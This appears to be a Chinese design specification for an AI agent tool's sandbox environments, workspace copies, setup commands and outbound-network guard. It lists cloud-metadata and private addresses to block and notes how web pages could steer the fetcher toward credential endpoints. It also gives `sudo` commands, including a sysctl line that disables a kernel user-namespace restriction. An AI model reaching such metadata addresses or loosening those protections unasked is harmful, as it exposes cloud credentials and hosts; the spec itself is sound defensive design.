- E-102 第一次起命令前，先起一个看门进程 `openagent __reap`（自己一个进程组），三个环境都用它。Windows 上等到登记头一个容器才起：那里的进程有作业对象兜着（E-104），只记在主程序自己的名册里，`stop`、`give_up` 照名册找。主程序往它的标准输入一行一条地登记：`p <进程组>` 加、`q <进程组>` 减、`c <引擎> <容器名>`、`d <容器名>`。读到结尾就说明主程序没了：在册的进程组整组强杀、容器删掉，10 秒内退出。它先死了，主程序写不进去时重起一个，把在册的重报一遍。不经环境起的进程也登记：`env::reap::{add, remove}(pgid)` 公开，连接池和外部执行器起、停进程时调；以下同样适用于 E-101、E-181 和重报。每条消息按管道会话与单调行序关联发送前封存的原始登记（含执行号、启动代、系统启动标识、创建身份），重报沿用原绑定，不按当前编号补认。加减名册、每次发信号及强杀、删容器前均核同一实例。直到动作结束用持有的作业、受控组长或引擎不可复用的实例 ID 固定目标，不能先查再按可复用的名字动手。缺证、已换主或不能固定时不发信号、不删容器、不撤登记，记录未核清并按 E-105 复查。另给 `stop(pgid, grace_ms)`，先发中断信号，到时整组强杀；Windows 上没有中断信号，直接收掉它的作业对象，不等（同 E-84）。
- E-181 `reap::give_up(session)`：会话停不下来、只好丢掉时调（`runner.md` R-84）。环境登记时带着会话，它只取该会话本次执行号登记，照 E-102 核绑定，写成 `k <进程组>`、`x <容器名>`，看门进程马上强杀、删掉。理由：主程序里管它的那条线程已经卡住了，要换一个进程来杀。
- E-103 起进程，立刻登记，再收输出。中间有微秒级的空当，正好在这时强杀会漏一条；Linux 的 `sandbox` 没有这个空当（`--die-with-parent`；写了上限的靠外层帮手核 `--parent`，E-190）。
- E-104 Windows 的进程由现成的作业对象管，看门进程只管容器：`c`、`d`、`x` 照做，`p`、`q`、`k` 三种行跳过。理由：作业对象已经收得干净；再照进程号杀一遍，那个号说不定已经是别的程序的。`give_up`（E-181）在 Windows 上由主程序照 E-102 固定原作业对象及目标，能保证只作用于原树才对领头的进程调 [`taskkill /T /F`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/taskkill)：作业对象的把手在卡住的那条线程手里，等不到它放手。父进程先退掉的孙子进程这样收不到，主程序退出时随作业对象一起收。看门进程起不来时命令照跑，`doctor` 里写明。
- 做不到的：macOS 上自己 `setsid` 脱离进程组的，强杀后可能留下。写进文档。

### 12.3 时限和退回 {#box-12-3}

- E-105 取消、超时到确认死掉：`local`、`sandbox` 2 秒，`container`、环境文件 5 秒。到时还在，结果照给，并写 `Custom{owner="bash", kind="leak"}`，带是什么没死。 RB-LIVE 的返回不代表交还写权。
  - E03 在现有环境按会话登记的边界提供执行记录接口，E08 在起进程前持久登记本次执行实例和可写边界，起后立即补齐 E-103 的进程组、作业或容器身份。用原实例租约目录的独立原子记录，未写成不派可写命令。实例号含每次启动唯一随机号，另核启动代、系统启动标识与创建身份；重用 PID、容器名、旧实例退出都无效。只存最少标识，路径照 R-115，普通工具和日志不是证明来源。先登记后执行之间断电、父先退而子孙仍在、失联、漏登记、看门没起都判未核清，不靠重复向裸 PID 发信号来探测。
  - E08 在 E-101、E-181 和正常关停时逐实例复查。须封住再次起写者的入口且所有后代、挂载与写句柄已失效，或有可信的写能力撤销证明。Unix 核实际进程组和隔离边界，Windows 核作业中活动进程，容器核引擎实例与挂载，远端须获同一实例的撤销确认。组外逃逸或身份不清时保留并提示隔离、核清与重试，不凭超时、leader 退出、锁消失、清理请求成功或人工改状态放行。保留终止证据到运行器持久接收，不因清理先删。E20 在交工具结果之前记 `leak` 和实例关联，正常结束也可核清；日志缺失、伪造或工具结果先到，都让运行器按未核清处理。
- E-106 隔离起不来不退回本机。要允许退回，就把 `env` 写成列表：`env = ["sandbox", "local"]`，按顺序用第一个能用的（类型是 `Vec<String>`，文件里写一个名字也收，约定 5.2；挑哪个、说哪一句由 `preset::first_usable` 给，`act.md` P-27）；不是第一个时，会话开头写一行 `sandbox is not available (<缺什么>); running in local as this flow allows`。

**为什么**：没用系统服务看门：不该逼人先装服务。**现有代码**：`KILL_WAIT_MS` 1 秒（`crates/agent-std/src/env/local_exec.rs:32`）、Windows 作业对象（`crates/agent-std/src/env/os_spawn.rs:63`）照用。**套用还是自己写**：标准库文件锁、`nix` 的 `killpg`。

**怎么测**：正常 `lease_live_instance_untouched`；`dropped_session_loses_its_processes`；出错 `reaper_ignores_garbage_lines`、`hung_container_engine_does_not_block_ready`、`listed_environment_falls_back_and_says_so`（P15-B12）；断电 `os_kill9_host_no_orphans`（2 秒内没有子孙进程，含连接池登记的）、`os_kill9_host_container_removed`；不许误伤 `second_instance_does_not_clean_first`、`pool_process_removed_is_not_killed`。

## 13 探测 {#box-13}

**做完是什么样**：`openagent doctor` 一行一档：能不能用、缺什么、怎么装。

**怎么做**

```rust
pub struct EnvReport { pub name: String, pub ok: bool, pub caps: EnvCaps, pub missing: Vec<Missing> }
pub struct Missing { pub what: String, pub fix: Vec<String> }
pub async fn probe(cfg: &BoxConfig) -> Vec<EnvReport>;          // 总共不超过 3 秒；一项超时就报它超时
pub struct EnvProbe { .. }                                      // 宿主造一个，放进 HostParts.envs
impl EnvProbe { pub fn new(cfg: BoxConfig) -> Arc<EnvProbe>; pub async fn refresh(&self, want: &[String] /* 选中的 env 名单 */); pub fn have(&self) -> Vec<EnvReport>; pub fn gone(&self) -> Option<String>; pub async fn again(&self) -> Option<String>; /* 容器引擎没了没有，E-207 */ }
/// 环境自己答“实际做到了什么”。默认实现全是假、空；别人写的环境用 ..Default::default()。
#[derive(Default)]
pub struct EnvCaps { pub name: String, pub how: String, pub writes: bool, pub hides: bool, pub net: Net, pub net_only: bool, pub net_off: bool, pub narrows: Narrows /* 一条命令能收到多窄，E-216 */,
                     pub limits: LimitCaps /* memory cpu pids disk 四个真假，missing: Option<Missing> 限不住的缺什么（E-192） */, pub jobs: bool, pub outside: bool,
                     pub heavy: bool /* 占不占“重的进程”名额；自带的只有 container 是真 */, pub ssh_agent: bool, pub keeps: bool /* 做得到 E-195 */, pub note: String,
                     pub programs: Vec<HostProgram> /* 你点过头的隔离外程序，照 want.programs 原样带出来（base.md B-264） */ }
```

- E-188 **自己写环境的人要守的一条：根目录里的文件，和本机 `EnvSpec.root` 那个目录是同一份，路径也一样。** 存档点、副本合并、交付、验收都由主程序直接读本机那个目录。挂得进去的（容器的目录挂载、virtiofs）天生就是；挂不进去的（云上的机器，Firecracker 只有块设备），`exec` 开始前送过去，`exec` 返回前、后台进程每次 `job` 答话前取回来，取不回来就让这次 `exec` 报错：这一段 1.5 由写环境的人自己做，环境文件只收挂得进去的（E-226）。公共测试照它查；测试用的内存环境没有真目录，点名跳过。
- E-195 **`EnvWant.keep`：关了再开，装过的东西还在。** 写了它，`close` 照样停进程、放掉内存，但家目录里的文件留着；同一个 `key` 再开就接着用；两个会话同时要同一个 `key`，后来的给一份拷贝；`days` 天没人开过，自己删。`/tmp` 和后台进程不保证。做不到的把 `EnvCaps.keeps` 答假，当没写办，不报错。自带的三个都答真：`container` 照 E-49，`sandbox`、`local` 用的就是你电脑上的家目录。公共测试照它查：`keeps` 是真的，在 `~/.cache` 里写一个文件，`close`，同一个 `key` 再开，读得到。谁填见 `base.md` B-256。理由：睡一觉再醒只要这一个键，不用另加停、醒、存、取四个方法；自带的容器和别人写的虚拟机守同一条规矩。
- E-110 真跑一次才算数，因为 Ubuntu 24.04 装了也可能被系统策略拦：macOS 跑 `sandbox-exec … /usr/bin/true`；Linux 用 E-30 同一个拼参数的函数跑 `/bin/true`（断网那份，才试得到回环）；容器问引擎那头是不是 Linux（E-40）。Linux 另有三样：
  - 报 `Can't mount proc` 的（很多 CI、开发容器），去掉 `--proc /proc` 再试；能成，以后都用这份参数，`note` 加 `process list of the outer container is visible`。
  - 起得来的，再试里面开一层 `bwrap`；不行就在 `note` 加 `programs with their own sandbox (Chrome) need --no-sandbox or outside: true here`。
  - 认发行版：读 `/etc/os-release`，引号去掉，先看 `ID`，不认识再依次看 `ID_LIKE` 里的词。`debian`、`ubuntu` → `sudo apt install <包>`；`rhel`、`centos`、`fedora` → `sudo dnf install <包>`；`arch` → `sudo pacman -S <包>`；`alpine` → `sudo apk add <包>`。都不认识、没有这个文件，只说包名，不猜命令：`install the bubblewrap package`。`tools.md` T-110、T-136 也照它。理由：改来的发行版多得列不完，`ID_LIKE` 写的就是它跟谁一家；猜错一条 `sudo` 命令，比只说包名更误事。
- E-170 宿主开会话以前调 `refresh(名单)`：照先后探，头一个能用的就停；一个都不能用，才把剩下的也探完（E-19 那句要写全）。60 秒内探过的不重探。三种全探只有 `probe`，`doctor` 用。对话先出提示符、在后台探，第一条消息发出前才等它。`plan`、`preset::resolve`、工厂都是同步的，只读 `have()`，自己不探。所以刚装好 docker，一分钟内就认得到，不用重启。登记过、`have()` 里没有的环境（例如别人加的）当它能用，起不来由它的工厂自己报。
- E-111 `caps().note` 是不超过 120 个词的英文，放进系统提示：能写哪、看不到哪、哪种网络、`outside` 怎么用、缺了哪层保护。

| 看到什么 | `what` | `fix` |
|---|---|---|
| 在容器里（有 `/.dockerenv`、`/run/.containerenv`、变量 `container`，或 `/proc/1/cgroup` 里有 `docker` `containerd` `kubepods` `lxc`），又没有 `bwrap` 或起不来。先看这一行 | `running inside a container, which is already the boundary` | `preset = "free"`；或 `env = "local"` |
| Linux 没有 `bwrap` | `bubblewrap is not installed` | `sudo apt install bubblewrap`（照上面“认发行版”换；认不出的是 `install the bubblewrap package`） |
| 报错有 `setting up uid map: Permission denied`、`No permissions to create a new namespace`、`loopback: Failed RTM_` | `this system does not let normal users create namespaces` | ① `printf '%s\n' 'abi <abi/4.0>,' 'include <tunables/global>' 'profile bwrap /usr/bin/bwrap flags=(unconfined) { userns, }' \| sudo tee /etc/apparmor.d/bwrap && sudo systemctl reload apparmor`，只放开 bwrap 一个；系统自带它的配置时（有 `/etc/apparmor.d/bwrap-userns-restrict`）没有这一条，免得重名 ② `sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0   # until reboot` |
| `/proc/version` 显示 WSL1 | `WSL1 cannot run a sandbox` | `wsl --set-version <发行版> 2` |
| Windows 原生 | `Windows has no built-in sandbox that openagent can use` | WSL2；容器；或写 `preset = "free"` |
| 没有容器引擎 | `no container engine found (looked for docker, podman, container)` | `install one` |
| 引擎装了没开 | `docker is not running: <第一行报错>` | `start it` |
| 引擎那头不是 Linux（E-40） | `docker runs windows containers; openagent needs Linux ones`（`windows` 换成它答的那个词） | `click the Docker icon in the taskbar, then "Switch to Linux containers"` |
| 镜像拉不到（第一次跑命令时才知道） | `could not pull <镜像>: <第一行报错>` | `check the network or set env.container.image` |
| 已经在别的隔离里 | `already inside a sandbox` | `env = "local"`，靠外面那层 |
| 库嵌在别人的程序里，没给帮手路径 | `no helper program was given` | 填 `HostParts.helper`（约定 10.1）；不填，命令和写文件照常，没有名单网络、landlock、看门进程 |

- E-203 **两样不拦的，体检照实说。** `probe.rs` 的两个函数，`openagent doctor` 的 `isolation` 一项各多打一行，不算坏：
  - `exposed(&BoxConfig, &HostDirs) -> Vec<String>`：平衡档里命令读得到的登录。E-171 谨慎档多藏的那几样，这台机器上有的才列；macOS 另加 `the login keychain`，ssh-agent 里有钥匙的加 `keys in your ssh-agent`。话是 `in preset "balanced", commands can read these logins: ~/.npmrc, ~/.config/gh. To hide one: [env.sandbox] hide = ["~/.npmrc"]; preset "careful" hides them all`。你已经写进 `hide` 的不列；默认就是谨慎档的不打这一行。
  - `cloud(&Machine) -> Option<&'static str>`：`/sys/class/dmi/id/sys_vendor` 是 `Amazon EC2`、`Google`、`DigitalOcean`、`Hetzner`、`Alibaba Cloud`、`Tencent Cloud`、`OpenStack Foundation` 之一，或者 `Microsoft Corporation` 而且 `product_name` 是 `Virtual Machine`：`this looks like a cloud machine (Amazon EC2): commands here can ask 169.254.169.254 for its cloud identity. If it has one, block it: sudo iptables -A OUTPUT -d 169.254.169.254 -m owner --uid-owner <用户名> -j REJECT`。
  - 断电不涉及：每次现看。
  - 理由：都收走，私有仓库拉不了、私有包装不了；一句不说，你会以为默认档连 `~/.npmrc` 都藏着。E-151 只管主程序自己，命令要的话直接就拿得到机器的云身份。

**套用还是自己写**：约 260 行；`crates/agent-cli/src/doctor_config.rs` 归别人，来调。

**怎么测**：正常 `probe_ok_reports_caps`、`readable_logins_are_listed`、`cloud_machine_is_told`；出错每一行一个用例，用假的命令输出；断电不涉及；不许误伤 `balanced_chat_never_asks_docker`、`unprobed_env_is_not_blocked`（P15-B11）、`bwrap_that_works_in_a_container_is_used`、`probe_old_bwrap_still_ok`、`docker_installed_later_is_seen`（假时钟过 60 秒）。

## 14 工作区副本 {#box-14}

**做完是什么样**：一个写手直接在你的项目里改。两个以上同时改，各拿一份副本，做完自动合回来；撞了先让写它的 agent 自己改。

### 14.1 接口 {#box-14-1}

```rust
pub enum How { Copy, Empty }
pub struct OpenReq { pub task: String, pub path: String, pub from: Option<PathBuf>, pub how: How,
                     pub at: Option<StepId> /* 用这个存档点的内容铺，不用项目现在的 */ }
pub struct Work { pub dir: PathBuf, pub input: PathBuf, pub from: Option<PathBuf>, pub tip: Option<String> /* E-177 */ }
pub fn can_clone(dir: &Path) -> bool;                          // 这个盘能不能写时复制
pub type MakeEnv = Arc<dyn Fn(PathBuf /* 根 */, Vec<PathBuf> /* 只读的 */) -> Result<Arc<dyn Env>, EnvError> + Send + Sync>;   // 这一步会话自己的那种环境，断网，只拿来跑 git，不带 setup needs keep；运行器给
pub async fn open(req: OpenReq, act: &Act, cfg: &BoxConfig, make: &MakeEnv) -> Result<Work, WorkError>;     // 已经有就原样返回
pub async fn merge(work: &Work, writes: Option<&[String]>, act: &Act, make: &MakeEnv) -> Result<Merged, WorkError>;
pub async fn changed(work: &Work) -> Option<Vec<save::Change>>;   // 从开工到现在改了哪些，只比清单和副本；清单没了是 None，不许回空表
pub async fn drop(work: Work, given: &[String] /* deliver 登记过的，相对 dir 的路径，运行器从 artifacts 里取 */, force: bool) -> Result<Vec<Extra>, WorkError>;
pub struct Merged { pub applied: Vec<String>, pub conflicts: Vec<Conflict>, pub extra: Vec<Extra>, pub notes: Vec<String> /* 合进了特别大的新文件，E-128 */ }
pub struct Conflict { pub path: String, pub kept_yours: bool /* 真 = 合到一半你刚改过，留着你的，别的已经合进去（E-127） */ }
```

- E-120 什么时候用由运行器定（R-122）：同一个项目上已有别的“会写”的步骤在跑，用 `Copy`；没有项目，用 `Empty`；否则直接在项目里改。
- 两个区：`work/<任务>/in`（输入，只读）、`work/<任务>/<路径>/dir`（干活）。交付物在 `deliver` 那一刻就拷进 `artifacts/<任务>/`（`ledger.md` L-96），版本、标记、分享、清理都认那一份，不另设交付区。清单 `base.jsonl`、合并计划 `merge.json` 放在 `dir` 旁边，不放里面：里面的东西命令改得到。

### 14.2 建副本 {#box-14-2}

- E-121 复制：git 跟踪的、没跟踪也没被忽略的、被忽略但不超过 1 MiB 的单个文件（例如 `.env`），所以未提交的改动都在。被忽略的**目录**（依赖、编译结果）不复制，靠第 15 节的准备命令重装，要带走看 E-177。用 `std::fs::copy`，macOS 上是写时复制。
- E-122 是 git 仓库的，先在隔离里跑 `git clone --no-hardlinks --no-checkout`，再放文件，再 `git reset`，副本里 `git log`、`git diff` 就能用。最后把远端换成项目自己的（也在隔离里做）：去掉 `clone` 写的 `origin`；把项目 `.git/config` 里的 `remote`、`branch`、`user` 三段抄过来（`ext::` 开头的网址不抄）；`refs/remotes/*` 从项目目录取过来，`refs/remotes/<远端>/HEAD` 照抄。所以副本里 `git push origin fix-1` 推的是真的远端，权限那边认默认分支（`act.md` P-16）也和项目里一样。理由：不换的话，`origin` 是你的项目目录，推不出去；你项目停在哪个分支，哪个就被当成默认分支，推 `main` 就不问了。子模块只带文件。主程序从不在项目、副本里跑 git：它们的 `.git` 可能被命令改过。合并用的 `git merge-file` 在空的临时目录里跑；E-125 要看 `HEAD` 的内容，也在隔离里取。
- E-177 `[env] copy_dirs = ["node_modules", "target"]`（默认空）：被忽略的目录，名字对得上就带过去，哪一层都算；再照跑准备命令，让它自己补差。只在能写时复制、和项目同一个盘时带：macOS 要是 APFS，用 `cp -Rc`；Linux 先拿一个文件试 `cp --reflink=always`，成了再 `cp -a --reflink=always`。不行就不带，`doctor` 写 `copy_dirs is set but this disk cannot clone files; copies start without them`。目录本身是链接的不带。没写这个键、盘又能写时复制、同一个项目上次准备超过 60 秒，`Work.tip` 带一句放进任务结果：`Setting up a copy of this project took 190 s last time. To reuse installed dependencies, add to config.toml: [env] copy_dirs = ["node_modules"]`，只列项目里真有的 `node_modules`、`target`。注意 `npm ci` 会先删 `node_modules`，要省时间写 `npm install`。理由：同一个项目并行 8 步，现在要重装 8 次、从零编译 8 次。
- E-167 `OpenReq.at` 有值：文件的名单和内容取自那个存档点（`act` 的 `save` 铺到副本目录），别的照 E-122、E-123。存档点不存的（被忽略的目录、单个超过 256 MiB 的）副本里也没有。找不到那个点就报 `savepoint <编号> is gone; see [retention] savepoints`，不拿现在的顶替。
- E-123 写一份清单 `base.jsonl`：每个文件的路径、类型、权限、大小、sha256。先写临时名再改名；没有清单就算没建完，删掉重建。

### 14.3 合并 {#box-14-3}

- E-124 一个项目同时只有一个合并（文件锁）。只比内容：`.git` 不比，副本里的提交变成没提交的改动。副本里新冒出来又被 `.gitignore` 忽略的（依赖、编译结果）不算；项目不是 git 也认 `.gitignore`。只比前两份（B、C）的那一半单独是 `changed`，验收和接手单用它问“这一步改了什么”（`verify.md` V-11、`connect.md` C-211）：副本里不存存档点的文件（`act.md` P-74），问 `save::diff` 问不出来。每个路径比三份：清单里的（B）、副本现在的（C）、项目现在的（P）：

| 情况 | 做什么 |
|---|---|
| C = B，或 P = C | 不动 |
| P = B，C 变了（改、加、删） | 用 C |
| 三个都不同，是文本，找得到 B 的内容 | `git merge-file -p --diff3`，合干净就用 |
| 其余（二进制、一边删一边改、没装 git） | 冲突 |

- E-125 B 的内容按哈希找：先看 `work/base/<sha256>`，再看 git 的 `HEAD`。合并每覆盖一个项目文件，先把旧内容存进 `work/base/`，第二个副本来合时就找得到。
- E-126 开始写以前比出冲突，只要有一个，**项目一个字都不改**。带冲突标记的内容写进副本，清单里这几个文件换成项目现在的版本，返回冲突列表。运行器让原会话改一轮再合；还不行变成待办。
- E-127 没冲突：先 `save::take(act, …)` 留存档点，再把计划 `merge.json`（每个路径从哪个哈希到哪个哈希）落盘，然后逐个“再比一次哈希、写临时文件、改名”：已经是新哈希就跳过，是旧哈希就写，两个都不是（你刚改过）就留着你的，列进冲突，标 `kept_yours`，别的照合。全做完删计划。断电后再调 `merge`，先做完计划。E-126 写副本也走这一套。

### 14.4 交付 {#box-14-4}

- E-128 步骤写了 `writes = list(…)` 的，清单外的改动不合，列进 `extra`；没写的全合。合进去的新文件单个超过 1 GiB 的，照合，不停不问，`Merged.notes` 里一个文件一行 `added a large file: <路径> (<大小>)`，大小写成 GiB，四舍五入到一位小数（1.24 往上收成 1.3 就说大了），由运行器带到任务结果末尾（`runner.md` R-122）。从 `merge.json` 里算，断电后接着合完的也说。理由：项目忽然大了，得知道是哪个。
- E-129 `Empty` 的目录里，`given` 是登记过交付的，不用管；没登记的由 `drop` 列出路径和大小，大的排前面，单个超过 1 GiB 的那一行末尾加 ` (large)`，目录留到 `[retention] work` 的 7 天，`openagent task result <编号> --take <路径>` 一条取走。`force` 才马上删。
- E-131 指到副本外面的符号链接，列为 `link points outside: <路径>`；设备文件、管道也只列名字，不去读。

**为什么**：没用 git 的合并：项目不一定是 git，还会动你仓库的索引、触发钩子。没用 `--shared` 克隆：原仓库清理时副本会坏。**套用还是自己写**：三方文本合并用 `git merge-file`。

**怎么测**：正常 `copy_dirs_only_when_cow`、`setup_still_runs_after_copy`、`merge_two_writers_different_files`、`merge_same_file_different_lines`、`open_at_savepoint_has_old_content`；出错 `host_never_runs_git_in_workspace`、`merge_conflict_writes_nothing`、`export_refuses_outside_link`、`open_at_missing_savepoint_says_so`；断电 `merge_crash_at_every_step`；不许误伤 `uncommitted_changes_in_copy`、`user_edit_during_run_kept`、`undeclared_file_listed`。

## 15 镜像和一次性准备 {#box-15}

**做完是什么样**：角色、流程里写明要什么程序、准备命令，第一次做，以后直接用。

**怎么做**：`EnvWant` 四个字段：`image`、`image_setup`（建进镜像的命令）、`needs`（要有的程序）、`setup`（在项目里跑的准备命令）；命令都是一行一条。用户在哪写、叫什么、几处都写了听谁的，看 `base.md` B-229。

- E-140 **`image_setup`：建进镜像的**，装系统软件、下大东西用，只管容器。用引擎的 `build`，内容是 `FROM <镜像摘要>` 加每条 `RUN`，标签 `openagent/env:<sha256(镜像摘要 + image_setup + 芯片) 前 16 位>`，已经有就直接用。联网、以 root 跑，看不到你的任何目录，所以要看锁文件的（`npm ci`）写在 `setup`。没建成报 `image_setup failed at step <n>: <命令>`，带最后 40 行。会话断网时：建过这份镜像的照用；来自会话写不到的地方（你的全局 `config.toml`、启用的包）照建；来自项目里的角色、流程的不建，报 `Unavailable`：`this container has no network, so image_setup from <文件> cannot run; put it in your own config.toml, or set env.container.image`。理由：项目里的这些文件会话自己能改（E-162），联网的构建会替断网的会话把话带出去。
- E-141 **`setup`：在根目录里逐条跑，三个环境一个意思。** 和普通命令同一套隔离，网络照 E-143；没有隔离的（`local`）起以前先问一声许不许（`LocalEnv::may_setup(f)`，`f` 收到这个环境自己和那几条命令，`build` 接到 `act.md` P-154 上，项目和档从哪来写在那里；没接就照跑）：不许就这次不跑、不写标记，要跑的那条照跑，末尾多一行说明，点过头以后下一条命令以前补跑；容器是起好以后 `docker exec`。拿不到 `EnvWant.secrets`，只拿得到 `keys` 的假口令（第 9 节）：它跑的脚本别的会话改得了，断网的会话准备时又连得到包仓库，给真值就会被带走。全成功就写标记 `work/setup/<哈希>`，里面记根目录、花了多久；根目录是副本的，再记它是哪个项目的副本（`open` 把项目根写在 `dir` 旁边的 `from` 里，准备时抄过来，E-177 靠它认）。哈希包含系统（容器写 `linux` 加这次用的镜像）、芯片、根目录、`setup`、根目录下这些文件的内容：`Cargo.lock package-lock.json pnpm-lock.yaml yarn.lock bun.lock uv.lock poetry.lock requirements.txt go.sum Gemfile.lock composer.lock`。
  - 容器在家目录里再放一份 `.oa-prepared`，内容就是这个哈希，由主程序写：先在家目录旁边写临时文件，再用 `os::rename_replace` 改名过去，同名的是个链接，换掉的是链接本身，不跟着走（和 `act.md` P-84 一个写法）。不用 `replace_file`：它会写进链接指的那份（约定第 16 节第 11 条），家目录里会话放得了链接。两处都对得上才跳过。理由：`pip install --user` 装进家目录，换了家目录就没了，只看根目录那份会以为装过。
  - 只读的会话（E-168）里哪条没成，不拦：输出末尾加 `[note] setup step <n> failed in this read-only session: <命令>`，接着跑后面的，不写标记。理由：`npm ci` 写不进根目录是必然的，干活的那步已经装好了，不该让复核的什么都跑不了。
- E-142 在第一次跑命令前做，同一个哈希同时只有一个在做（文件锁），别的等它。失败不写标记，报 `setup failed at step <n>: <命令>`，带最后 40 行；断着网的容器，后面再接一行 `this container has no network: put downloads in image_setup, or use env = "sandbox"`（Windows 上照 E-19 换）。上限 30 分钟。
- E-143 准备命令能用的网，不比会话自己的宽：会话是“通”就通；是名单，就用这份名单；是“断”，`sandbox` 给谨慎档那份包仓库名单（`act.md` P-24），做完照旧断着，`container` 限不了名单，照样断着（E-142 那句说怎么办）。名单外的报 `blocked: connect <host>:<port> | rule: network list (setup) | to allow: add "<host>" to [workspace."<路径>"] net`。`setup`、`image_setup` 只能来自配置、角色文件、流程的 `[defaults]`、包，单个步骤写不了，不可信项目写的不读（`base.md` B-229）。
- E-144 办公镜像 `packs/images/office/`：LibreOffice、`tools.md` 第 9、10 节用到的 Python 库、中文字体、tesseract 和它的 `chi_sim`、`eng` 两份语言数据（测试查这两份在不在）；基础镜像按摘要钉死，Python 包带锁文件；在你的机器上建一次。

**为什么**：断网时装不了包，所以至少给它包仓库。不给全通：锁文件一变准备命令就重跑，而锁文件、角色文件会话自己能改（E-162），给了全通，名单档、断网档的会话留一段脚本，下次一开就能连到任何地方。还剩一个小口子：包仓库自己也收发布，带着别人的令牌能传出去，不拆加密内容分不出来；要一点都出不去，就别写 `setup`，用 `image_setup` 或事先做好的镜像。

**怎么测**：正常 `setup_runs_once`；出错 `setup_failure_shows_step_and_tail`；断电 `setup_killed_midway_reruns`；不许误伤 `lockfile_change_reruns_setup`、`read_only_session_goes_on_without_setup`、`no_setup_no_delay`、`image_used_last_week_is_kept`。

## 16 主程序自己上网 {#box-16}

**做完是什么样**：抓网页、回调、下载、远程 MCP 用同一个客户端；网页骗不动它去碰云凭证地址或我们自己的控制口。

**怎么做**

```rust
// agent-std/src/net/guard.rs
pub struct Rules { pub allow: Vec<String> /* [net] private；调用的人再补上你亲手写在连接、[mcp.*] 里的那个主机 */, pub own_ports: Vec<u16>, pub max_redirects: u8 /* 10 */,
                   pub said: Vec<String> /* 你在这个对话里亲手写过的主机，E-151；只有 fetch 填 */ }
impl Rules { pub fn of(cfg: &Config, dirs: &Dirs) -> Rules; }  // 名单取 [net] private，自己的端口读 gateway.json；调用的人都用它
pub fn client(rules: Rules) -> Result<GuardedClient, GuardError>;
pub fn addr_class(ip: IpAddr) -> AddrClass;                  // Public | Loopback | Private | Metadata；第 8 节的代理也用
pub fn upstream(cfg: &Config) -> Option<Upstream>;           // 我们自己往外连经哪个代理：先看 [net] proxy，再看环境变量，base.md B-293
pub fn note(host: &str, headers: &HeaderMap, addr: Option<IpAddr> /* 真连上的那个；走代理的空 */);   // 三个都是 E-236
pub fn skew_ms(host: &str) -> i64;
pub fn others_up(host: &str) -> bool;
```

- E-150 `reqwest` 的客户端只有四处能造：这里、发模型请求的 `provider/http.rs`、带钥匙的转发口 `env/keys.rs`、连本机 Gateway 和设备那条线（`connect.md` 11.2）的 `agent-client/src/remote.rs`；测试按源码查。换令牌、回调、下载都从这里拿客户端。只许 `http`、`https`。每次请求、每次跳转都查网址里写的地址和解析出来的每一个地址。不许的剔掉，全剔光就拦；只连留下的。
  - 凭证会话可控出站的每一跳都先按 `act.md` 第 6.2 节核对实际去处。已有禁止先执行，未获准前不发 DNS 查询、不预连、不转给上级代理。批准后仍须检查解析结果和 E-151。代理、带钥匙的转发口和复用连接同样执行，不能核对就不发。
- E-236 **顺手记两样**，只在内存里：每台主机的钟和本机差多少，它最后一次答话是几点。回应一到就记，模型那边 `provider/http.rs` 也调 `guard::note(host, headers, addr)`，`addr` 是真连上的那个地址（`reqwest` 的 `remote_addr()`），走代理的给空。网址写的是本机的（`127.0.0.1`、`localhost`、`[::1]`）不记：本机模型的钟就是本机的，记了会把真的差盖成 0。带 `Age` 的只算答过话，它的 `Date` 不用：那是中间存着的旧回应，能差几个小时。最多 64 台，满了丢最久没答话的。
  - `guard::skew_ms(host) -> i64`：本机比它快多少，慢了是负的；它没答过，用最近答过话的外网主机的；都没有答 0。理由：按主机分开，内网一台钟错了的机器，只影响问它自己的那几次。
  - `guard::others_up(host) -> bool`：除了它，最近 2 分钟有没有别的主机答过话；问的是外网的，只数外网的，问内网的都数。有，就不是断网，是它自己连不上。是不是外网，看 `addr_class(addr)` 是不是 `Public`，走代理的、没答过话的当外网：家里的模型机一直答话，不说明外面通。
- E-151 `Metadata` 默认拦：`169.254.0.0/16`、`fe80::/10`、`fd00:ec2::/32`、`100.100.100.200`、`168.63.129.16`；`[net] private` 里写了那个准确地址（写网段、写域名不算）就放。`Loopback`（`127/8`、`::1`；`0.0.0.0`、`::` 也算：系统连它们就是连本机，当成公网，后半句就白拦了）放，但拦我们自己的端口（`gateway.json`），这一条没有配置能放开。`Private`（`10/8`、`172.16/12`、`192.168/16`、`100.64/10`、`fc00::/7`）拦，`allow` 或 `said` 里有就放。`said` 是你在这个对话里亲手写过的主机（`act.md` P-52 的 `Act::said`），跳转去的每一跳照样比；对 `Metadata` 和我们自己的端口不算。理由：你说“读一下 `http://wiki.corp/x`”，平衡档的 `curl` 本来就去得了，`fetch` 拦着只是多绕一圈；网页、来信里写的不算你写的，骗不动它。`198.18.0.0/15` 当 `Public`，原因见 8.1。先把“IPv6 里包着 IPv4”的写法还原再判。
- E-152 走代理（`base.md` B-293）时地址由代理解析，只查写在网址里的主机。
- E-153 文字：`blocked: fetch <url> | rule: private address (net.private) | to allow: add "<host>" to net.private`；元数据地址的办法是 `add "<ip>" to net.private; note that it hands out cloud credentials`。

**为什么**：网页能靠跳转让主程序替它扫内网。模型请求不走它：本地模型常在内网地址上。**现有代码**：`reqwest` 已有。**套用还是自己写**：用 `reqwest` 的自定义解析和跳转策略。

**怎么测**：正常 `guard_public_ok`；出错 `guard_redirect_to_metadata`、`guard_dns_changes_between_hops`（第二次解析换成内网）、`guard_dns_mixed_answers`、`guard_v4_mapped_v6`；断电不涉及；不许误伤 `guard_own_dev_server_ok`、`guard_fake_ip_ok`、`guard_configured_intranet_ok`、`guard_metadata_ok_when_listed`、`intranet_page_you_typed_opens`。

### 16.1 给浏览器看本机的网页 {#box-16-1}

**做完是什么样**：它做的网页，它自己打得开、看得到，也能印成 PDF、截图；页里藏的本机文件一个也带不出来。

**怎么做**

```rust
// agent-std/src/env/page.rs
pub struct Page { /* 端口、32 位随机的一段、停的开关 */ }
impl Page { pub async fn open(env: Arc<dyn Env>, net: Net /* 网页引得到外面哪些 https */) -> io::Result<Page>;                   // 工作区里的文件
            pub async fn one(name: &str, bytes: Vec<u8>, net: Net) -> io::Result<Page>;                                    // 只有这一个文件
            pub fn url_of(&self, file: &Path) -> Option<String>;   // http://127.0.0.1:<端口>/<这个文件自己的随机>/<相对工作区的路径>；不在工作区里答空。`net` 不是 Open 的，给的是外框页的地址
